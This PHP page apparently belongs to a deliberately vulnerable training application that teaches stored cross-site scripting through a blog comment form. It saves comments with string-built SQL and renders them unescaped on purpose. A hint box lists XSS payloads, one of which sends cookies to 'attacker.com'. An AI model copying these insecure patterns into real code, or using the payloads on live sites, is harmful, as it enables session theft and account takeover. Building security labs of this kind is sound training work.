<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'XSS Stored';
include '../includes/header.php';
$success='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $comment=$_POST['comment']??'';
    $uid=$_SESSION['user_id'];
    $uname=$_SESSION['username'];
    // STORED XSS - NO SANITIZATION
    mysqli_query($conn,"INSERT INTO comments (user_id,username,comment) VALUES ($uid,'$uname','$comment')");
    siem_log($conn,'CRITICAL','XSS_STORED',"Stored XSS submitted by $uname",$comment);
    $success='Comment posted!';
}
$comments_res=mysqli_query($conn,"SELECT * FROM comments ORDER BY created_at DESC LIMIT 20");
$comments=[];
while($r=mysqli_fetch_assoc($comments_res)) $comments[]=$r;
?>
<div class="container">
<div class="page-title">💾 XSS — Stored (Blog Comments)</div>
<div class="page-desc">ID: xss-03 | CRITICAL — Comments stored and rendered without sanitization</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">✍️ Post Comment</div>
  <?php if($success): ?><div class="alert alert-success"><?php echo $success; ?></div><?php endif; ?>
  <form method="POST">
    <div class="form-group"><label>Comment (inject XSS here!)</label><textarea name="comment" placeholder="Write a comment... or inject XSS!"></textarea></div>
    <button type="submit" class="btn btn-danger">Post Comment</button>
  </form>
</div>
<div class="card">
  <div class="card-title">💬 Comments (rendered as-is)</div>
  <?php foreach($comments as $c): ?>
  <div style="border-bottom:1px solid var(--border);padding:10px 0;">
    <div style="font-size:11px;color:var(--text3);"><?php echo htmlspecialchars($c['username']); ?> — <?php echo $c['created_at']; ?></div>
    <div style="margin-top:4px;"><?php echo $c['comment']; /* INTENTIONALLY VULNERABLE */ ?></div>
  </div>
  <?php endforeach; ?>
</div>
</div>
<div class="card" style="margin-top:0;">
<div class="card-title">💡 Stored XSS Payloads</div>
<div class="grid-2">
<div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads</div>
<code>&lt;script&gt;alert('Stored XSS!')&lt;/script&gt;</code><br>
<code>&lt;img src=x onerror=alert(document.cookie)&gt;</code><br>
<code>&lt;script&gt;document.body.innerHTML='&lt;h1&gt;Hacked&lt;/h1&gt;'&lt;/script&gt;</code><br>
<code>&lt;script&gt;new Image().src='http://attacker.com/?c='+document.cookie&lt;/script&gt;</code>
</div>
<div class="hint-box hint-tip"><div class="hint-title">💡 Why Stored XSS is Critical</div>
Payload saved in DB — fires for EVERY user who views page!<br>
Can steal admin cookies, perform actions as admin.
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
